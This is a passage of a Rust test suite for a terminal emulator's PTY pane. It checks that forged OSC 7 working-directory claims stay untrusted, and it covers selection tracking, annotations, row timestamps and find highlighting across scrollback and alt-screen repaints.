    let mut input_pane = startup_owned_pane(&tmp);
    input_pane.write_input(b"q");
    assert!(
        !input_pane.cwd_seed_is_safe(),
        "after input has been written, a non-shell foreground group suppresses the seed"
    );
}

/// OSC 7 updates `shell_cwd` (with percent-decoding) while `local_shell_cwd`
/// rejects remote hostnames even for locally existing paths and accepts
/// `localhost` when it matches the kernel cwd.
#[test]
fn osc7_updates_cwd_and_trusts_only_verified_local_host() {
    let tmp = tempfile::tempdir().unwrap();
    let script = "printf '\\033]7;file://anyhost/tmp/croft%%20dir\\007ok1\\n'; read x; printf '\\033]7;file://prod-db-1/tmp\\007ok2\\n'; sleep 30";
    let mut term =
        PtyTerminal::new_running("/bin/sh", &[String::from("-c"), script.into()], tmp.path())
            .unwrap();
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.trim() == "ok1"));
    assert_eq!(
        term.shell_cwd(),
        Some(std::path::PathBuf::from("/tmp/croft dir")),
        "OSC 7 must percent-decode and update shell_cwd"
    );

    term.write_input(b"\n");
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.trim() == "ok2"));
    assert_eq!(term.shell_cwd(), Some(std::path::PathBuf::from("/tmp")));
    assert_eq!(
        term.local_shell_cwd(),
        None,
        "a path reported by another machine must not be reused locally"
    );

    let script = "printf '\\033]7;file://localhost/tmp\\007ok\\n'; sleep 30";
    let term2 = PtyTerminal::new_running(
        "/bin/sh",
        &[String::from("-c"), script.into()],
        std::path::Path::new("/tmp"),
    )
    .unwrap();
    wait_for_grid(&term2, |ls| ls.iter().any(|l| l.trim() == "ok"));
    assert_eq!(
        term2.local_shell_cwd(),
        Some(std::path::PathBuf::from("/tmp")),
        "a localhost report matching the kernel cwd is trusted (RFC 8089)"
    );
}

/// A foreground process that owns the tty (an ssh client, exactly)
/// controls everything the pane prints — including an OSC 7 report
/// impersonating this machine's own hostname. The self-reported host
/// is no proof of locality then: `local_shell_cwd` must refuse while
/// the shell is not the foreground group, whatever the claim says.
#[test]
fn a_foreground_process_cannot_impersonate_a_local_cwd_report() {
    let out = std::process::Command::new("hostname").output().unwrap();
    let local = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if local.is_empty() {
        return;
    }
    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new(tmp.path()).unwrap();
    let mut waited = 0u32;
    while waited < 4000 && !term.foreground_is_shell() {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    // Wait for the shim's initial prompt-time OSC 7 so the loop below
    // waits on the forged claim itself (#69).
    let mut waited = 0u32;
    while waited < 4000 && term.shell_cwd().is_none() {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    term.write_input(
        format!("sleep 0.5; printf '\\033]7;file://{local}/tmp\\007'; sleep 10\n").as_bytes(),
    );
    let mut waited = 0u32;
    while waited < 4000 && term.foreground_is_shell() {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert!(!term.foreground_is_shell(), "staging: a job owns the tty");
    let claim = std::path::PathBuf::from("/tmp");
    let mut waited = 0u32;
    while waited < 6000 && term.shell_cwd().as_deref() != Some(claim.as_path()) {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert_eq!(term.shell_cwd(), Some(claim), "staging: claim captured");
    assert_eq!(
        term.local_shell_cwd(),
        None,
        "a tty-owning foreground process must not place local splits by claim"
    );
}

/// A forged local-looking OSC 7 claim from a foreground job stays untrusted
/// after the job exits — both when captured before exit (stale cache) and
/// when buffered in the PTY and parsed only after the shell regains the tty.
#[test]
fn forged_osc7_claims_from_dead_jobs_stay_untrusted() {
    let Some(zsh) = zsh_or_skip() else { return };
    let tmp = tempfile::tempdir().unwrap();
    // zsh -f: job control without shell integration, so nothing overwrites
    // the forged claim when the shell returns to its prompt.
    let mut term =
        PtyTerminal::new_running(zsh, &[String::from("-f"), String::from("-i")], tmp.path())
            .unwrap();
    let mut waited = 0u32;
    while waited < 4000 && !term.foreground_is_shell() {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }

    // Phase 1: claim captured while job owns tty, then job exits.
    term.write_input(
        b"/bin/sh -c 'sleep 1; printf \"\\033]7;file://localhost/tmp\\007\"; sleep 1'\n",
    );
    let mut waited = 0u32;
    while waited < 8000
        && !(term.foreground_is_shell()
            && term.shell_cwd() == Some(std::path::PathBuf::from("/tmp")))
    {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert_eq!(term.shell_cwd(), Some(std::path::PathBuf::from("/tmp")));
    assert!(term.foreground_is_shell());
    assert_eq!(
        term.local_shell_cwd(),
        None,
        "a stale claim from a dead foreground job must never become trusted"
    );

    // Phase 2: reader parsing stalled behind the term lock until after the
    // job exits and the shell owns the tty again.
    let forged = tmp.path().join("forged");
    std::fs::create_dir(&forged).unwrap();
    let term_arc = term.term.clone();
    term.write_input(
        format!(
            "/bin/sh -c 'sleep 1; printf \"\\033]7;file://localhost{}\\007\"; sleep 1'\n",
            forged.display()
        )
        .as_bytes(),
    );
    let mut waited = 0u32;
    while waited < 4000 && term.foreground_is_shell() {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert!(!term.foreground_is_shell(), "staging: second job took tty");
    std::thread::sleep(std::time::Duration::from_millis(150));
    let guard = term_arc.lock();
    let mut waited = 0u32;
    while waited < 8000 && !term.foreground_is_shell() {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert!(
        term.foreground_is_shell(),
        "staging: second job died while parsing was stalled"
    );
    std::thread::sleep(std::time::Duration::from_millis(300));
    drop(guard);
    let mut waited = 0u32;
    while waited < 4000 && term.shell_cwd().as_deref() != Some(forged.as_path()) {
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert_eq!(term.shell_cwd(), Some(forged));
    assert_eq!(
        term.local_shell_cwd(),
        None,
        "a claim parsed only after its job died must not be trusted"
    );
}

// =========================================================================
// Streaming & alt-screen selection, annotations, timestamps & capture jump
// =========================================================================

/// A primary-screen selection stays glued to its content while output streams
/// both while scrollback is still growing and after the scrollback ring has
/// saturated.
#[test]
fn selection_tracks_content_across_unsaturated_and_saturated_streaming() {
    let tmp = tempfile::tempdir().unwrap();
    let go1 = tmp.path().join("go1");
    let go2 = tmp.path().join("go2");
    let go3 = tmp.path().join("go3");
    // Gate each phase separately so `seq 1 5200` cannot start and evict
    // phase-1's `"60"` and `"TARGET-line"` rows from the 5000-line scrollback
    // ring before phase-1's assertions run. The newline-less ready markers let
    // the test wait until each sentinel's trailing newline has scrolled before
    // capturing its grid row and setting the selection.
    let script = format!(
        "t=TAR; r=READ; echo \"${{t}}GET-line\"; printf \"${{r}}Y-1\"; until [ -e \"{}\" ]; do sleep 0.05; done; printf '\\n'; seq 1 60; until [ -e \"{}\" ]; do sleep 0.05; done; seq 1 5200; echo \"${{t}}GET-sat\"; printf \"${{r}}Y-sat\"; until [ -e \"{}\" ]; do sleep 0.05; done; printf '\\n'; seq 6001 6060; sleep 30",
        go1.display(),
        go2.display(),
        go3.display(),
    );
    let mut term =
        PtyTerminal::new_running("/bin/sh", &[String::from("-c"), script], tmp.path()).unwrap();

    // Phase 1: unsaturated scrollback growth.
    let mut waited = 0u32;
    let line1 = loop {
        let (lines, top) = term.grid_lines();
        if lines.iter().any(|l| l == "READY-1") {
            let idx = lines
                .iter()
                .position(|l| l.starts_with("TARGET-line"))
                .expect("first sentinel must precede READY-1");
            break top + idx as i32;
        }
        assert!(waited < 8000, "first sentinel never arrived");
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    };
    term.set_selection(Some(Selection {
        anchor: (line1, 0),
        head: (line1, 30),
        block: false,
    }));
    assert_eq!(term.selection_text(), "TARGET-line");

    std::fs::File::create(&go1).unwrap();
    let mut waited = 0u32;
    while !term.grid_lines().0.iter().any(|l| l == "60") {
        assert!(waited < 8000, "phase-1 streamed output never arrived");
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert!(
        term.term.lock().grid().history_size() < SCROLLBACK_LINES,
        "phase 1 must stay unsaturated"
    );
    assert_eq!(
        term.selection_text(),
        "TARGET-line",
        "selection must follow content while scrollback grows"
    );
    let sel = term.selection().expect("selection survives streaming");
    assert!(
        sel.anchor.0 < line1,
        "reported endpoints re-anchor upward as lines scroll into history"
    );

    // Phase 2: saturated scrollback ring rotation.
    std::fs::File::create(&go2).unwrap();
    let mut waited = 0u32;
    let line2 = loop {
        let (lines, top) = term.grid_lines();
        if lines.iter().any(|l| l == "READY-sat") {
            let idx = lines
                .iter()
                .position(|l| l.starts_with("TARGET-sat"))
                .expect("saturated sentinel must precede READY-sat");
            break top + idx as i32;
        }
        assert!(waited < 12000, "saturated sentinel never arrived");
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    };
    let hist_at_select = term.term.lock().grid().history_size();
    assert_eq!(
        hist_at_select, SCROLLBACK_LINES,
        "setup must saturate scrollback before phase-2 streaming"
    );
    term.set_selection(Some(Selection {
        anchor: (line2, 0),
        head: (line2, 30),
        block: false,
    }));
    assert_eq!(term.selection_text(), "TARGET-sat");

    std::fs::File::create(&go3).unwrap();
    let mut waited = 0u32;
    while !term.grid_lines().0.iter().any(|l| l == "6060") {
        assert!(waited < 8000, "phase-2 streamed output never arrived");
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    assert_eq!(
        term.term.lock().grid().history_size(),
        hist_at_select,
        "setup must saturate scrollback before phase-2 streaming"
    );
    assert_eq!(
        term.selection_text(),
        "TARGET-sat",
        "selection must follow content even with history_size saturated"
    );
}

/// Alt-screen selections follow repaints, go dormant while scrolled off-screen
/// (keeping copy text), recover when back, and disambiguate repeated rows via
/// their neighbours.
#[test]
fn alt_screen_selection_follows_repaints_and_repeated_rows() {
    let (_tmp, mut t) = quiet_pty();
    feed_pty(
        &t,
        b"\x1b[?1049h\x1b[H\x1b[2Jalpha one\r\nbravo two\r\ncharlie three\r\ndelta four",
    );
    t.set_selection(Some(Selection {
        anchor: (1, 0),
        head: (1, 8),
        block: false,
    }));
    assert_eq!(t.selection_text(), "bravo two");

    // Repaint scrolled up one line.
    feed_pty(
        &t,
        b"\x1b[H\x1b[2Jbravo two\r\ncharlie three\r\ndelta four\r\necho five",
    );
    t.rebase_selection();
    assert_eq!(t.selection_text(), "bravo two");
    assert_eq!(t.selection().unwrap().anchor.0, 0);

    // Scrolled completely off-screen: dormant highlight, remembered copy text.
    feed_pty(
        &t,
        b"\x1b[H\x1b[2Jfoxtrot six\r\ngolf seven\r\nhotel eight\r\nindia nine",
    );
    t.rebase_selection();
    assert!(t.alt_sel.as_ref().is_some_and(|a| a.dormant));
    assert_eq!(t.selection_text(), "bravo two");

    // Scrolled back into view.
    feed_pty(
        &t,
        b"\x1b[H\x1b[2Jalpha one\r\nbravo two\r\ncharlie three\r\ndelta four",
    );
    t.rebase_selection();
    assert!(t.alt_sel.as_ref().is_some_and(|a| !a.dormant));
    assert_eq!(t.selection().unwrap().anchor.0, 1);
    assert_eq!(t.selection_text(), "bravo two");

    // Repeated divider rows: neighbours (bravo/charlie) break the tie over
    // a closer lookalike at row 4.
    feed_pty(
        &t,
        b"\x1b[H\x1b[2Jalpha\r\n-----\r\nbravo\r\n-----\r\ncharlie",
    );
    t.set_selection(Some(Selection {
        anchor: (3, 0),
        head: (3, 4),
        block: false,
    }));
    assert_eq!(t.selection_text(), "-----");
    feed_pty(
        &t,
        b"\x1b[H\x1b[2Jbravo\r\n-----\r\ncharlie\r\ndelta\r\n-----",
    );
    t.rebase_selection();
    let anchor = t.alt_sel.as_ref().expect("anchor survives");
    assert_eq!(
        anchor.top, 1,
        "highlight must follow its own copy (neighbours bravo/charlie)"
    );
    assert_eq!(
        t.selection.map(|s| (s.anchor, s.head)),
        Some(((1, 0), (1, 4)))
    );
    assert_eq!(t.selection_text(), "-----");
}

/// Alt-screen selections clip to surviving rows when app chrome covers an edge
/// and to surviving prefix/suffix spans when a floating pill covers mid-row,
/// while preserving the full remembered copy text.
#[test]
fn alt_screen_selection_clips_under_chrome_and_floating_pills() {
    let (_tmp, mut t) = quiet_pty();
    feed_pty(
        &t,
        b"\x1b[?1049h\x1b[H\x1b[2Jalpha one\r\nbravo two\r\ncharlie three\r\ndelta four\r\necho five",
    );
    t.set_selection(Some(Selection {
        anchor: (1, 0),
        head: (3, 9),
        block: false,
    }));
    assert_eq!(t.selection_text(), "bravo two\ncharlie three\ndelta four");

    // Bottom edge covered by app chrome: surviving rows stay highlighted.
    feed_pty(
        &t,
        b"\x1b[H\x1b[2Jbravo two\r\ncharlie three\r\n> INPUT BOX\r\n> more chrome\r\n> even more",
    );
    t.rebase_selection();
    let anchor = t.alt_sel.as_ref().expect("anchor survives");
    assert!(!anchor.dormant);
    assert_eq!(
        anchor.visible.as_deref(),
        Some([(0, 0, u16::MAX), (1, 0, u16::MAX)].as_slice())
    );
    assert_eq!(t.selection_text(), "bravo two\ncharlie three\ndelta four");

    // Scrolled back: fully visible again with no clip.
    feed_pty(
        &t,
        b"\x1b[H\x1b[2Jalpha one\r\nbravo two\r\ncharlie three\r\ndelta four\r\necho five",
    );
    t.rebase_selection();
    let anchor = t.alt_sel.as_ref().expect("anchor survives");
    assert!(!anchor.dormant);
    assert_eq!(anchor.visible, None);

    // Floating pill overlaid mid-row preserves both prefix and suffix clips.
    feed_pty(
        &t,
        b"\x1b[H\x1b[2Jalpha one\r\nbravo two words here\r\ncharlie three words here\r\ndelta four words here\r\necho five",
    );
    t.set_selection(Some(Selection {
        anchor: (1, 0),
        head: (3, 20),
        block: false,
    }));
    feed_pty(
        &t,
        b"\x1b[H\x1b[2Jalpha one\r\nbravo two words here\r\ncharlie three[ PILL ]here\r\ndelta four words here\r\necho five",
    );
    t.rebase_selection();
    let anchor = t.alt_sel.as_ref().expect("anchor survives");
    assert!(!anchor.dormant);
    let clips = anchor.visible.as_ref().expect("partially covered");
    assert!(
        clips.contains(&(1, 0, u16::MAX)) && clips.contains(&(3, 0, u16::MAX)),
        "intact rows keep full highlight: {clips:?}"
    );
    assert!(
        clips
            .iter()
            .any(|&(l, lo, hi)| l == 2 && lo == 0 && (12..14).contains(&hi)),
        "covered row keeps surviving prefix: {clips:?}"
    );
    assert!(
        clips
            .iter()
            .any(|&(l, lo, hi)| l == 2 && lo == 21 && hi == 24),
        "covered row keeps surviving suffix: {clips:?}"
    );
}

/// Soft-wrapped logical lines copy without spurious newlines while hard breaks
/// keep them; primary selections survive alt-screen trips while alt selections
/// die on exit; and bottom-up alt-screen drags from blank rows survive release.
#[test]
fn alt_screen_drag_primary_round_trip_and_soft_wrap_selection() {
    let (_tmp, mut t) = quiet_pty();
    let area = Rect::new(0, 0, 40, 10);
    let mut buf = Buffer::empty(area);
    (&mut t).render(area, &mut buf);
    let cols = t.term.lock().columns();

    // Soft-wrapped line rejoins; hard break retains '\n'.
    feed_pty(&t, b"\r\n");
    let start = t.term.lock().grid().cursor.point.line.0;
    let long: String = "abcdefghij".repeat(6);
    feed_pty(&t, long.as_bytes());
    t.set_selection(Some(Selection {
        anchor: (start, 0),
        head: (start + 1, cols.saturating_sub(1) as u16),
        block: false,
    }));
    assert_eq!(
        t.selection_text(),
        long,
        "wrapped rows must rejoin without a newline"
    );
    feed_pty(&t, b"\r\nsecond");
    t.set_selection(Some(Selection {
        anchor: (start + 1, 0),
        head: (start + 2, 6),
        block: false,
    }));
    assert!(
        t.selection_text().contains('\n'),
        "hard row break still copies as two lines: {:?}",
        t.selection_text()
    );

    // Primary selection survives alt round-trip; alt selection dies on exit.
    feed_pty(&t, b"\r\nhello world\r\n");
    let (lines, top) = t.grid_lines();
    let line = top
        + lines
            .iter()
            .position(|l| l.starts_with("hello"))
            .expect("fed line present") as i32;
    t.set_selection(Some(Selection {
        anchor: (line, 0),
        head: (line, 4),
        block: false,
    }));
    assert_eq!(t.selection_text(), "hello");
    feed_pty(&t, b"\x1b[?1049h\x1b[H\x1b[2Jvim vim vim");
    t.rebase_selection();
    feed_pty(&t, b"\x1b[?1049l");
    t.rebase_selection();
    assert_eq!(
        t.selection_text(),
        "hello",
        "primary selection freezes across an alt-screen trip"
    );
    feed_pty(&t, b"\x1b[?1049h\x1b[H\x1b[2Jquick brown fox");
    t.set_selection(Some(Selection {
        anchor: (0, 0),
        head: (0, 4),
        block: false,
    }));
    assert_eq!(t.selection_text(), "quick");
    feed_pty(&t, b"\x1b[?1049l");
    t.rebase_selection();
    assert!(
        t.selection().is_none(),
        "alt-screen selection dies with the alternate grid"
    );

    // Bottom-up drag from a blank row stays visible across animated repaints
    // and captures a definitive anchor on release.
    t.last_inner = Rect::new(0, 0, 40, 10);
    feed_pty(
        &t,
        b"\x1b[?1049h\x1b[H\x1b[2Jalpha one\r\nbravo two\r\ncharlie three\r\n\r\ntokens 42",
    );
    t.start_selection_at(5, 3);
    feed_pty(&t, b"\x1b[5;1Htokens 43\x1b[K");
    t.extend_selection_to(0, 1);
    assert!(
        !t.alt_sel.as_ref().expect("anchor present").dormant,
        "a held drag never hides itself"
    );
    assert_eq!(t.selection_text(), "bravo two\ncharlie three\n");
    t.end_drag();
    feed_pty(
        &t,
        b"\x1b[H\x1b[2Jnew line\r\nalpha one\r\nbravo two\r\ncharlie three\r\n\r\ntokens 44",
    );
    t.rebase_selection();
    assert_eq!(t.selection().expect("survives").normalised().0, 2);
    assert_eq!(t.selection_text(), "bravo two\ncharlie three\n");
}

#[test]
fn alt_screen_edge_autoscroll_forwards_wheel_to_the_tracking_app() {
    let tmp = tempfile::tempdir().unwrap();
    let mut t = PtyTerminal::new_running("/bin/cat", &[String::from("-v")], tmp.path()).unwrap();
    feed_pty(&t, b"\x1b[?1049h\x1b[?1002h\x1b[?1006h\x1b[H\x1b[2J");
    t.last_inner = Rect::new(0, 0, 40, 10);
    t.set_selection(Some(Selection {
        anchor: (2, 0),
        head: (2, 5),
        block: false,
    }));
    t.autoscroll_select(1, 5);
    assert_eq!(
        t.selection().unwrap().head.0,
        9,
        "the head re-pins to the bottom edge row"
    );
    let mut waited = 0u32;
    // SGR wheel-down at 1-based cell (6, 10): `ESC[<65;6;10M`.
    while !t.grid_lines().0.iter().any(|l| l.contains("[<65;6;10M")) {
        assert!(waited < 8000, "the app never received the wheel report");
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
}

#[test]
fn annotations_anchor_to_content_and_ride_the_scrollback() {
    let tmp = tempfile::tempdir().unwrap();
    let script = "n=note; echo ${n}-worthy-line; read x; i=0; while [ $i -lt 30 ]; do echo fill-$i; i=$((i+1)); done; sleep 30";
    let mut term =
        PtyTerminal::new_running("/bin/sh", &[String::from("-c"), script.into()], tmp.path())
            .unwrap();
    term.last_inner = Rect {
        x: 0,
        y: 0,
        width: 80,
        height: 24,
    };
    let mut waited = 0u32;
    while !term
        .grid_lines()
        .0
        .iter()
        .any(|l| l.starts_with("note-worthy-line"))
    {
        assert!(waited < 8000, "line never arrived");
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    let (lines, top) = term.grid_lines();
    let line = top
        + lines
            .iter()
            .position(|l| l.starts_with("note-worthy-line"))
            .unwrap() as i32;
    let clock = term.scroll_clock();
    term.add_annotation(line, clock, 0, 16, String::from("this is where it broke"));
    let (idx, text) = term
        .annotation_at(3, line as u16)
        .expect("the annotated cell must resolve");
    assert_eq!(idx, 0);
    assert_eq!(text, "this is where it broke");
    assert!(
        term.annotation_at(30, line as u16).is_none(),
        "cells past the span carry no note"
    );

    term.write_input(b"\n");
    let mut waited = 0u32;
    while !term.grid_lines().0.iter().any(|l| l.starts_with("fill-29")) {
        assert!(waited < 8000, "filler never arrived");
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
    let mut waited = 0u32;
    let (expect_line, cur) = loop {
        let (lines, top) = term.grid_lines();
        let expect_line = top
            + lines
                .iter()
                .position(|l| l.starts_with("note-worthy-line"))
                .unwrap() as i32;
        let cur = term.annotations_current();
        if (cur.len() == 1 && cur[0].0 == expect_line) || waited >= 2000 {
            break (expect_line, cur);
        }
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    };
    assert_eq!(cur.len(), 1);
    assert_eq!(
        cur[0].0, expect_line,
        "the annotation must still sit on its content line"
    );
    assert_eq!(cur[0].3, "this is where it broke");
}

/// Annotations hide while an alt-screen app owns the viewport, translate at
/// the caller's snapshot clock, pin to their open-time clock when committed
/// after output streamed, and survive scrollback ring saturation.
#[test]
fn annotations_pin_hide_on_alt_screen_and_survive_saturation() {
    let (_tmp, mut t) = quiet_pty();
    t.last_inner = Rect::new(0, 0, 80, 24);

    // Alt-screen hiding and restoration.
    feed_pty(&t, b"annotated content row\r\n");
    let clock = t.scroll_clock();
    t.add_annotation(0, clock, 0, 15, String::from("existing note"));
    assert!(t.annotation_at(3, 0).is_some());
    feed_pty(&t, b"\x1b[?1049h\x1b[Hvim-owns-this-screen");
    assert!(
        t.annotation_at(3, 0).is_none(),
        "no hit while the alternate screen is up"
    );
    feed_pty(&t, b"\x1b[?1049l");
    assert!(
        t.annotation_at(3, 0).is_some(),
        "back on primary screen the note resolves again"
    );

    // Lookup translates at the caller's snapshot clock even after output lands.
    let (_, snap_clock) = t.selection_and_clock();
    let mut fill = String::new();
    for i in 0..30 {
        fill.push_str(&format!("late-{i}\r\n"));
    }
    feed_pty(&t, fill.as_bytes());
    assert_eq!(
        t.annotations_at_clock(snap_clock)[0].0,
        0,
        "translated at the captured clock, the note still names line 0"
    );

    // Commit after 40 rows streamed while typing still pins to capture time.
    feed_pty(&t, b"target-line alpha\r\n");
    let (lines, top) = t.grid_lines();
    let target_line = top
        + lines
            .iter()
            .position(|l| l.starts_with("target-line"))
            .unwrap() as i32;
    let open_clock = t.scroll_clock();
    let mut while_typing = String::new();
    for i in 0..40 {
        while_typing.push_str(&format!("while-typing-{i}\r\n"));
    }
    feed_pty(&t, while_typing.as_bytes());
    t.add_annotation(target_line, open_clock, 0, 11, String::from("deferred"));
    let deferred_row = t
        .annotations_current()
        .into_iter()
        .find(|(_, _, _, text)| text == "deferred")
        .expect("deferred annotation survives")
        .0;
    {
        let term = t.term.lock();
        let text = extract_selection_text(&term, deferred_row, 0, deferred_row, 20);
        assert!(
            text.starts_with("target-line alpha"),
            "deferred note pinned to wrong row: {text:?}"
        );
    }

    // Ring saturation past SCROLLBACK_LINES keeps tracking via scroll clock.
    let mut pre = String::new();
    for i in 0..5200 {
        pre.push_str(&format!("pre-{i}\r\n"));
    }
    feed_pty(&t, pre.as_bytes());
    feed_pty(&t, b"note-worthy-marker here\r\n");
    let (lines, top) = t.grid_lines();
    let sat_line = top
        + lines
            .iter()
            .position(|l| l.starts_with("note-worthy-marker"))
            .unwrap() as i32;
    let sat_clock = t.scroll_clock();
    t.add_annotation(sat_line, sat_clock, 0, 18, String::from("pinned"));
    let mut post = String::new();
    for i in 0..60 {
        post.push_str(&format!("post-{i}\r\n"));
    }
    feed_pty(&t, post.as_bytes());
    let pinned_row = t
        .annotations_current()
        .into_iter()
        .find(|(_, _, _, text)| text == "pinned")
        .expect("saturated annotation survives rotation")
        .0;
    let term = t.term.lock();
    let text = extract_selection_text(&term, pinned_row, 0, pinned_row, 25);
    assert!(
        text.starts_with("note-worthy-marker"),
        "note must follow content through ring rotation, got {text:?}"
    );
}

/// Row arrival timestamps record per-chunk times (#170), survive an alt-screen
/// round-trip, keep advancing past scrollback saturation, and are populated
/// end-to-end by the real PTY reader thread.
#[test]
fn row_timestamps_stamp_via_reader_and_survive_alt_and_saturation() {
    // Deterministic unit path: per-chunk stamps, alt-screen freeze, saturation.
    let (_tmp, t) = quiet_pty();
    let mut prev = 0i64;
    feed_pty(&t, b"first-marker\r\n");
    t.stamp_chunk_for_test(&mut prev, 1000);
    feed_pty(&t, b"second-marker\r\n");
    t.stamp_chunk_for_test(&mut prev, 1400);
    let (lines, top) = t.grid_lines();
    let a = lines
        .iter()
        .position(|l| l.starts_with("first-marker"))
        .unwrap();
    let b = lines
        .iter()
        .position(|l| l.starts_with("second-marker"))
        .unwrap();
    assert_eq!(t.row_time(top + a as i32), Some(1000));
    assert_eq!(t.row_time(top + b as i32), Some(1400));

    let before = t.line_time_entries_for_test();
    let (first_id, first_ms) = before[0];
    assert_eq!(first_ms, 1000);
    feed_pty(&t, b"\x1b[?1049h\x1b[Hpager-screen");
    t.stamp_chunk_for_test(&mut prev, 2000);
    feed_pty(&t, b"\x1b[?1049l");
    t.stamp_chunk_for_test(&mut prev, 3000);
    let after = t.line_time_entries_for_test();
    assert_eq!(
        before.iter().map(|&(k, _)| k).collect::<Vec<_>>(),
        after.iter().map(|&(k, _)| k).collect::<Vec<_>>(),
        "alt-screen round-trip must not wipe or invent stamped rows"
    );
    assert_eq!(
        after.iter().find(|&&(k, _)| k == first_id).unwrap().1,
        1000,
        "old row keeps its original arrival time"
    );

    let mut chunk = String::new();
    for i in 0..5300 {
        chunk.push_str(&format!("s-{i}\r\n"));
    }
    feed_pty(&t, chunk.as_bytes());
    t.stamp_chunk_for_test(&mut prev, 4000);
    let max1 = t.line_time_entries_for_test().last().unwrap().0;
    let mut more = String::new();
    for i in 0..100 {
        more.push_str(&format!("t-{i}\r\n"));
    }
    feed_pty(&t, more.as_bytes());
    t.stamp_chunk_for_test(&mut prev, 5000);
    let max2 = t.line_time_entries_for_test().last().unwrap().0;
    assert!(
        max2 >= max1 + 100,
        "row ids must keep advancing after saturation (got {max1} then {max2})"
    );

    // End-to-end: the real reader thread stamps arriving rows.
    let tmp = tempfile::tempdir().unwrap();
    let live = PtyTerminal::new_running(
        "/bin/sh",
        &[
            String::from("-c"),
            String::from("a=first; echo ${a}-marker; sleep 30"),
        ],
        tmp.path(),
    )
    .unwrap();
    let mut waited = 0u32;
    loop {
        let (lines, top) = live.grid_lines();
        if let Some(idx) = lines.iter().position(|l| l.starts_with("first-marker")) {
            assert!(
                live.row_time(top + idx as i32).is_some(),
                "the reader thread must stamp rows it delivers"
            );
            break;
        }
        assert!(waited < 8000, "marker never arrived");
        std::thread::sleep(std::time::Duration::from_millis(20));
        waited += 20;
    }
}

/// A captured line wider than the pane appears in the grid as a WRAPPED
/// first row (a prefix of the needle): the jump must find it, must not
/// be fooled by an unrelated short row sharing the prefix (only rows
/// that really soft-wrap qualify for the reverse arm), and must skip
/// continuation rows so the newest-first scan can't land mid-line.
#[test]
fn capture_jump_matches_wrapped_lines_without_false_prefixes() {
    let (_tmp, mut t) = quiet_pty();
    let area = Rect::new(0, 0, 40, 12);
    let mut buf = Buffer::empty(area);
    (&mut t).render(area, &mut buf);
    let needle: String = format!("error[E0308]: {}", "x".repeat(60))
        .chars()
        .take(60)
        .collect();
    feed_pty(&t, b"\r\nerror[E0308]: unrelated short\r\n");
    assert_eq!(
        t.find_captured_line(&needle, None),
        None,
        "a short non-wrapped lookalike must not match"
    );
    let full = format!("error[E0308]: {}", "x".repeat(60));
    feed_pty(&t, full.as_bytes());
    let start = t.term.lock().grid().cursor.point.line.0 - 1;
    assert_eq!(
        t.find_captured_line(&needle, None),
        Some(start),
        "the wrapped line's FIRST row is the jump target, not its continuation"
    );
}

// =========================================================================
// Rendering, find, SGR/ANSI export, wide chars, tabs, redaction & triggers
// =========================================================================

/// Terminal find joins soft-wrapped rows and maps offsets back to grid lines
/// (#1275), locates live grid output via `find_next_match`, and paints matches
/// as a readable amber tint on Croft Loch vs black-on-gold on boxed themes.
#[test]
fn terminal_find_wrapping_matching_and_highlighting() {
    let rows = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
    let joined = join_wrapped_rows(
        rows(&["abc", "def", "gh", "solo", "x"]),
        &[true, true, false, false, false],
        -3,
    );
    assert_eq!(
        joined
            .iter()
            .map(|l| (l.text.as_str(), l.start))
            .collect::<Vec<_>>(),
        [("abcdefgh", -3), ("solo", 0), ("x", 1)]
    );
    assert_eq!(joined[0].row_lens, [3, 3, 2]);
    assert_eq!(joined[0].line_of(0), -3);
    assert_eq!(joined[0].line_of(3), -2);
    assert_eq!(joined[0].line_of(7), -1);
    assert_eq!(joined[0].line_of(99), -1);
    assert_eq!(joined[1].line_of(2), 0);

    let tmp = tempfile::tempdir().unwrap();
    let mut term = PtyTerminal::new_running(
        "/bin/sh",
        &[
            String::from("-c"),
            String::from("n=nee; printf \"find the ${n}dle here\\n\"; sleep 30"),
        ],
        tmp.path(),
    )
    .unwrap();
    wait_for_grid(&term, |ls| ls.iter().any(|l| l.starts_with("find the")));
    let (lines, top) = term.grid_lines();
    let row = lines
        .iter()
        .position(|l| l.contains("needle"))
        .expect("needle on grid");
    let hit = crate::find::find_next_match(
        &lines,
        "needle",
        crate::search::SearchOpts::default(),
        0,
        0,
        false,
    )
    .expect("search must find the printed needle");
    assert_eq!(hit.row, row);
    assert!(top + hit.row as i32 >= top);

    term.set_search(
        Some(String::from("needle")),
        crate::search::SearchOpts::default(),
    );
    let area = Rect::new(0, 0, 60, 10);
    term.last_inner = Rect::new(1, 1, 58, 8);
    let needle_cells = |buf: &Buffer| -> Vec<(u16, u16)> {
        (0..area.height)
            .find_map(|y| {
                let row: String = (0..area.width).map(|x| buf[(x, y)].symbol()).collect();
                let col = row.find("find the needle")?;
                let x0 = row[..col].chars().count() as u16 + 9;
                Some((x0..x0 + 6).map(|x| (x, y)).collect())
            })
            .expect("the output row rendered")
    };
    let gold = Color::Rgb(0xff, 0xd7, 0x4a);

    assert!(
        crate::theme::tones(term.theme).is_some(),
        "Croft Loch default"
    );
    let mut buf = Buffer::empty(area);
    Widget::render(&mut term, area, &mut buf);
    for (x, y) in needle_cells(&buf) {
        let cell = &buf[(x, y)];
